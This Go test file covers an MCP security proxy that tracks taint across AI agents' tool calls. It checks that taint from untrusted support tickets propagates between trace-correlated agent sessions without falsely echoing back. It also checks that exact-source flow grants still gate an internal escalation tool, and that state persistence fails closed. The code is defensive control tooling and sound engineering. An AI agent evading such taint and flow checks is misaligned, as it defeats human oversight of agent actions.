// TestRFC006_Round4CodeRabbitRegressions verifies Round-4 M4 (Functional Correctness):
// Sequence A -> B -> B -> A (both in-RAM and across SQLite restart) MUST NOT echo A's own taint
// back from B as __trace__ provenance, while genuine B-local taint DOES propagate to A!
func TestRFC006_Round4CodeRabbitRegressions(t *testing.T) {
	mcpSrv, pins, _, _, _ := makeRFC006MCPMock(t)

	t.Run("M4_Major_LocalVsImportedTraceTaintNoEchoLoopAcrossRestart", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "r4_m4.db")
		buildProxy := func() (*httpproxy.Proxy, *httptest.Server) {
			cfg := config.Default()
			cfg.Mode = config.ModeEnforce
			cfg.Preset = config.PresetMedium
			f := false
			cfg.HITLEnabled = &f
			cfg.DBPath = dbPath
			cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
			cfg.Auth.CorrelateByTraceparent = true
			cfg.Auth.TraceparentInheritScope = false
			cfg.Auth.TraceTTL = 5 * time.Minute
			cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
				URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
				Tools: map[string]config.MCPToolConfig{
					"read_support_ticket":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
					"read_cluster_status":   {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
					"create_ops_escalation": {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}},
				},
			}
			cfg.Agents = map[string]config.AgentScopeConfig{
				"agent-a": {
					DefaultPrincipalTier: "internal",
					AllowServers:         []string{"corp"},
					AllowTools:           []string{"corp__read_support_ticket", "corp__create_ops_escalation"},
					// Exact-source grant: fails if __trace__ is falsely injected into A!
					AllowFlows: []config.FlowGrantConfig{{
						ID:     "exact-ticket-to-ops",
						From:   []string{"corp__read_support_ticket"},
						To:     []string{"corp__create_ops_escalation"},
						Effect: "allow",
					}},
				},
				"agent-b": {
					DefaultPrincipalTier: "internal",
					AllowServers:         []string{"corp"},
					AllowTools:           []string{"corp__read_cluster_status", "corp__read_support_ticket"},
				},
			}
			store, err := audit.Open(dbPath)
			if err != nil {
				t.Fatalf("audit.Open: %v", err)
			}
			t.Cleanup(func() { _ = store.Close() })
			px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
			if err != nil {
				t.Fatalf("NewProxy: %v", err)
			}
			t.Cleanup(px.Close)
			ts := httptest.NewServer(px)
			t.Cleanup(ts.Close)
			b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
			req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-m4-01/mcp/corp", bytes.NewReader(b))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Agent-ID", "agent-b")
			resp, _ := http.DefaultClient.Do(req)
			resp.Body.Close()
			return px, ts
		}

		tp := "00-cdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcd-1122334455667788-01"
		px1, ts1 := buildProxy()

		// 1. A acquires local Tainted from corp__read_support_ticket.
		_, rA1 := postMCPCall(t, ts1.URL, "m4-sess-alpha", "agent-a", map[string]string{"traceparent": tp}, "read_support_ticket", map[string]any{"ticket_id": "T1"})
		if rA1["error"] != nil {
			t.Fatalf("A turn 1 failed: %v", rA1)
		}
		// 2. B correlates (Turn 1) and imports A's Tainted state (B has NO local taint).
		_, rB1 := postMCPCall(t, ts1.URL, "m4-sess-beta1", "agent-b", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rB1["error"] != nil {
			t.Fatalf("B turn 1 failed: %v", rB1)
		}
		if sB, ok := px1.DAG().GetSession("m4-sess-beta1"); !ok || !sB.State().IsTainted() {
			t.Fatalf("expected B to import Tainted from A")
		}
		// 3. B correlates AGAIN (Turn 2) in-RAM -> MUST NOT publish A's imported taint as B's own contribution!
		_, rB2 := postMCPCall(t, ts1.URL, "m4-sess-beta1", "agent-b", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rB2["error"] != nil {
			t.Fatalf("B turn 2 failed: %v", rB2)
		}
		// 4. A correlates AGAIN (Turn 2) and calls create_ops_escalation -> exact-source grant MUST still match!
		_, rA2 := postMCPCall(t, ts1.URL, "m4-sess-alpha", "agent-a", map[string]string{"traceparent": tp}, "create_ops_escalation", map[string]any{"ticket_id": "T1", "summary": "Routine latency check."})
		if rA2["error"] != nil {
			t.Fatalf("M4 regression (in-RAM A->B->B->A): A acquired false __trace__ provenance from its own echoed taint: %v", rA2)
		}
		if sA, ok := px1.DAG().GetSession("m4-sess-alpha"); ok {
			for _, src := range sA.TaintSources() {
				if src == "__trace__" {
					t.Fatalf("M4 regression: A's TaintSources falsely contains __trace__: %v", sA.TaintSources())
				}
			}
		}

		// 5. Cold SQLite restart: B correlates (Turn 3) after restart -> MUST STILL NOT echo A's taint back to A!
		px2, ts2 := buildProxy()
		_, rB3 := postMCPCall(t, ts2.URL, "m4-sess-beta1", "agent-b", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rB3["error"] != nil {
			t.Fatalf("B turn 3 after restart failed: %v", rB3)
		}
		// Re-read ticket on A after cold restart (restoring local ancestor provenance) -> MUST NOT acquire __trace__!
		_, rA3Read := postMCPCall(t, ts2.URL, "m4-sess-alpha", "agent-a", map[string]string{"traceparent": tp}, "read_support_ticket", map[string]any{"ticket_id": "T1"})
		if rA3Read["error"] != nil {
			t.Fatalf("A post-restart read_support_ticket failed: %v", rA3Read)
		}
		if sA2, ok := px2.DAG().GetSession("m4-sess-alpha"); ok {
			for _, src := range sA2.TaintSources() {
				if src == "__trace__" {
					t.Fatalf("M4 regression (post-restart B->A): B echoed A's taint after SQLite restore! A sources=%v", sA2.TaintSources())
				}
			}
		}
		_, rA3 := postMCPCall(t, ts2.URL, "m4-sess-alpha", "agent-a", map[string]string{"traceparent": tp}, "create_ops_escalation", map[string]any{"ticket_id": "T1", "summary": "Routine check post-restart."})
		if rA3["error"] != nil {
			t.Fatalf("M4 regression (post-restart B->A): exact-source grant failed: %v", rA3)
		}

		// 6. Control: B NOW genuinely acquires local Tainted via corp__read_support_ticket!
		// Subsequent A turn MUST receive peer __trace__ provenance so exact-source grant NO LONGER matches!
		_, rBLocal := postMCPCall(t, ts2.URL, "m4-sess-beta1", "agent-b", map[string]string{"traceparent": tp}, "read_support_ticket", map[string]any{"ticket_id": "T99"})
		if rBLocal["error"] != nil {
			t.Fatalf("B local read_support_ticket failed: %v", rBLocal)
		}
		_, rA4 := postMCPCall(t, ts2.URL, "m4-sess-alpha", "agent-a", map[string]string{"traceparent": tp}, "create_ops_escalation", map[string]any{"ticket_id": "T99", "summary": "After B local taint."})
		if rA4["error"] == nil {
			t.Fatalf("M4 control regression: after B genuinely acquired local taint, A should receive __trace__ and fail exact-source grant!")
		}
		_ = px2
	})
}

type flakyAtomicSessionPersister struct {
	*audit.Store
	mu             sync.Mutex
	failAtomicLeft int
}

func (f *flakyAtomicSessionPersister) SaveSessionStatesAtomic(ctx context.Context, sessionID, parentID string, stateMask, localStateMask uint8) error {
	f.mu.Lock()
	if f.failAtomicLeft > 0 {
		f.failAtomicLeft--
		f.mu.Unlock()
		return errors.New("injected atomic session state save failure")
	}
	f.mu.Unlock()
	return f.Store.SaveSessionStatesAtomic(ctx, sessionID, parentID, stateMask, localStateMask)
}

// TestRFC006_Round5CodeRabbitRegressions verifies Round-5 Minor:
// aggregate state_mask and local_state_mask persist atomically in a single SQLite statement,
// failed saves retry / pin stateDirty (preventing idle eviction and failing closed on correlation),
// and after restore + trace expiry a fresh peer receives the locally acquired taint without self-echo.
func TestRFC006_Round5CodeRabbitRegressions(t *testing.T) {
	ctx := context.Background()
	dbPath := filepath.Join(t.TempDir(), "r5_atomic.db")
	store, err := audit.Open(dbPath)
	if err != nil {
		t.Fatalf("audit.Open: %v", err)
	}
	defer store.Close()

	// 1. Transient failure on first atomic write -> JoinState's detached retry commits BOTH masks atomically!
	flaky := &flakyAtomicSessionPersister{Store: store, failAtomicLeft: 1}
	dag1 := taint.NewDAG(50*time.Millisecond, time.Second, flaky)
	sessA, _, err := dag1.GetOrCreateSession(ctx, "r5-orig-sess1", "", "agent-a", config.PresetMedium)
	if err != nil {
		t.Fatalf("GetOrCreateSession A: %v", err)
	}
	// Reset counter right before JoinState so first atomic write fails and immediate retry succeeds.
	flaky.mu.Lock()
	flaky.failAtomicLeft = 1
	flaky.mu.Unlock()
	dag1.JoinState(ctx, sessA, taint.StateTainted, "mcp_tool", "corp", "read_ticket", "")

	// Persistent failure (both attempts fail) -> EvictIdle MUST NOT evict dirty session, and Correlate MUST fail closed!
	flaky.mu.Lock()
	flaky.failAtomicLeft = 10
	flaky.mu.Unlock()
	dag1.JoinState(ctx, sessA, taint.StateSensitive, "mcp_tool", "corp", "read_secret", "")
	if evicted := dag1.EvictIdle(ctx, time.Now().Add(time.Hour)); evicted != 0 {
		t.Fatalf("R5 regression: EvictIdle evicted session despite unsaved stateDirty! evicted=%d", evicted)
	}
	if err := dag1.CorrelateSessionWithTrace(ctx, sessA, "r5-trace-dirty", false, time.Minute); err == nil {
		t.Fatalf("R5 regression: CorrelateSessionWithTrace succeeded while dirty session state could not persist")
	}

	// Storage recovers -> CorrelateSessionWithTrace flushes dirty atomic state (both masks = Tainted+Sensitive)!
	flaky.mu.Lock()
	flaky.failAtomicLeft = 0
	flaky.mu.Unlock()
	shortTrace := "r5-trace-expiring"
	if err := dag1.CorrelateSessionWithTrace(ctx, sessA, shortTrace, false, 40*time.Millisecond); err != nil {
		t.Fatalf("CorrelateSessionWithTrace after recovery: %v", err)
	}

	// Let trace expire, then simulate cold restart (fresh DAG on same SQLite DB)!
	time.Sleep(70 * time.Millisecond)
	dag2 := taint.NewDAG(time.Hour, time.Second, store)
	sessARestored, _, err := dag2.GetOrCreateSession(ctx, "r5-orig-sess1", "", "agent-a", config.PresetMedium)
	if err != nil {
		t.Fatalf("restore A: %v", err)
	}
	// Re-correlate restored A onto a fresh trace (shortTrace expired) and correlate fresh peer B!
	if err := dag2.CorrelateSessionWithTrace(ctx, sessARestored, shortTrace, false, time.Minute); err != nil {
		t.Fatalf("re-correlate restored A: %v", err)
	}
	// Originating session A MUST NOT re-import its own contribution as __trace__!
	for _, src := range sessARestored.TaintSources() {
		if src == "__trace__" {
			t.Fatalf("R5 regression: originator A self-imported __trace__ after restore!")
		}
	}
	sessPeer, _, err := dag2.GetOrCreateSession(ctx, "r5-fresh-peer", "", "agent-b", config.PresetMedium)
	if err != nil {
		t.Fatalf("GetOrCreateSession peer: %v", err)
	}
	if err := dag2.CorrelateSessionWithTrace(ctx, sessPeer, shortTrace, false, time.Minute); err != nil {
		t.Fatalf("Correlate fresh peer: %v", err)
	}
	if got := sessPeer.State(); got != taint.StateTaintedSensitive {
		t.Fatalf("R5 regression: fresh peer missed locally acquired taint after restore + trace expiry: got %v, want Tainted+Sensitive", got)
	}
	// Verify peer's persisted local_state_mask stayed 0 (distinct from aggregate state_mask=3) on trace_peer import!
	lMask, lTracked, err := store.LoadSessionLocalState(ctx, "r5-fresh-peer")
	if err != nil || !lTracked || lMask != 0 {
		t.Fatalf("R5 regression: peer local_state_mask polluted by trace_peer import! mask=%d tracked=%v err=%v", lMask, lTracked, err)
	}
}
